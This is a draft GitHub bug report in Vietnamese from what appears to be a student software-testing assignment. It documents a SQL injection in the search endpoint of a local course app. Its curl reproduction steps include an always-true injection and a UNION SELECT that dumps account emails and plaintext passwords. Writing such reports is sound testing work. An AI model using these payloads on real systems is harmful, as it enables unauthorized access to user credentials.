<!-- Bản nháp issue. Dán phần từ dòng "Tiêu đề" trở xuống vào GitHub; sinh viên tự tạo issue bằng tay. -->

**Tiêu đề:** [SEC-05] SQL injection ở GET /api/products?search=: đọc được email và mật khẩu của mọi tài khoản mà không cần đăng nhập

**Loại:** Bảo mật · **Yêu cầu liên quan:** SEC-05; FR-05 (tìm kiếm theo tên sản phẩm)

## Môi trường

| | |
|---|---|
| SUT | EShop backend (`eshop-sut-main/backend`), bật bằng `node server.js`, cổng 3000 |
| Phiên bản SUT | Bản phát cho môn học, không có lịch sử git nên không có mã commit. README của SUT ghi "Phiên bản: 2.0 — Cập nhật: 2026-05-14"; `backend/package.json` ghi `1.0.0`. SHA-256 của `backend/server.js`: `47573ce5a6bf9a894748d2bb56cc8d1659ad7acd033fdd6db6b3e4d9473eb487` |
| Node.js | v22.23.4 (express ^5.2.1, sqlite3 ^6.0.1, jsonwebtoken ^9.0.3) |
| Hệ điều hành | Ubuntu 24.04.5 LTS, kernel 7.0.0-44, máy `home` (Dell Latitude 3520) |
| Dữ liệu | Backend vừa khởi động lại: 2 user, 5 sản phẩm, 0 đơn hàng |
| Công cụ | `curl` trên chính máy chạy backend |

## Các bước tái hiện

1. Đối chứng, từ khóa không khớp gì:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode 'search=zzz'
   ```
2. Một dấu nháy đơn:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=a'b"
   ```
3. Điều kiện luôn đúng:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=zzz' OR '1'='1' --"
   ```
4. `UNION` sang bảng `users`:
   ```
   curl -s -G http://localhost:3000/api/products --data-urlencode "search=zzz' UNION SELECT id,email,password,role,null,null FROM users --"
   ```

Không lệnh nào gửi token.

## Kết quả mong đợi

Trích nguyên văn README của SUT, bảng Yêu cầu Bảo mật:

> | SEC-05 | Truy vấn CSDL phải dùng Parameterized Query, không nối chuỗi trực tiếp. |

Và FR-05: "Thanh tìm kiếm tìm theo tên sản phẩm."

Từ khóa phải được coi là dữ liệu: bước 2, 3, 4 phải trả `[]` (không có sản phẩm nào tên như vậy), mã 200.

## Kết quả thực tế

| Bước | Thực tế |
|---|---|
| 1 | `[]`, HTTP 200 |
| 2 | **HTTP 500**, body `<h1>Database Error</h1><p>SQLITE_ERROR: near "b": syntax error</p>` |
| 3 | HTTP 200, trả về **cả 5 sản phẩm** |
| 4 | HTTP 200, trả về **mọi dòng của bảng `users`**, đặt trong khuôn sản phẩm |

Output của bước 4 (rút gọn):

```
[{"id":1,"name":"admin@eshop.com","price":"Admin123!","description":"admin","imageUrl":null,"category_id":null},
 {"id":2,"name":"test@eshop.com","price":"Test1234!","description":"user","imageUrl":null,"category_id":null}, ...]
```

Từ khóa được ghép thẳng vào câu SQL, nên người gọi viết được câu truy vấn tùy ý. Thông báo lỗi của SQLite cũng lộ ra ngoài.

## Mức độ nghiêm trọng

**Nghiêm trọng.** Một request GET công khai, không cần tài khoản, lấy được email và mật khẩu dạng rõ của mọi người dùng, kể cả admin; từ đó chiếm được quyền admin. Vi phạm trực tiếp SEC-05. Phần ghi/xóa dữ liệu qua lỗi này chưa được thử.

## Bằng chứng

- Lệnh và output đầy đủ của lần tái hiện ngày 01/12/2026: [`evidence/bugs/BUG-03_sql_injection_tim_kiem.log`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/evidence/bugs/BUG-03_sql_injection_tim_kiem.log)
- Script tái hiện: [`scripts/bugs/tai_hien.sh`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/scripts/bugs/tai_hien.sh)
- Lần quan sát đầu tiên (30/11/2026, chỉ bước 2): [`report/01_khao_sat_endpoint.md`](https://github.com/d1nhnguyen/HW05_23120031/blob/main/report/01_khao_sat_endpoint.md), mục 1.2. Bước 3 và 4 được thử lần đầu ở lần tái hiện này.

## Ảnh cần đính kèm (sinh viên tự chụp)

1. Terminal: lệnh ở bước 2 và trang lỗi `SQLITE_ERROR`.
2. Terminal: lệnh ở bước 4 và output có `admin@eshop.com` cùng mật khẩu.
3. (Tùy chọn) Ô tìm kiếm của frontend web với từ khóa `a'b`.
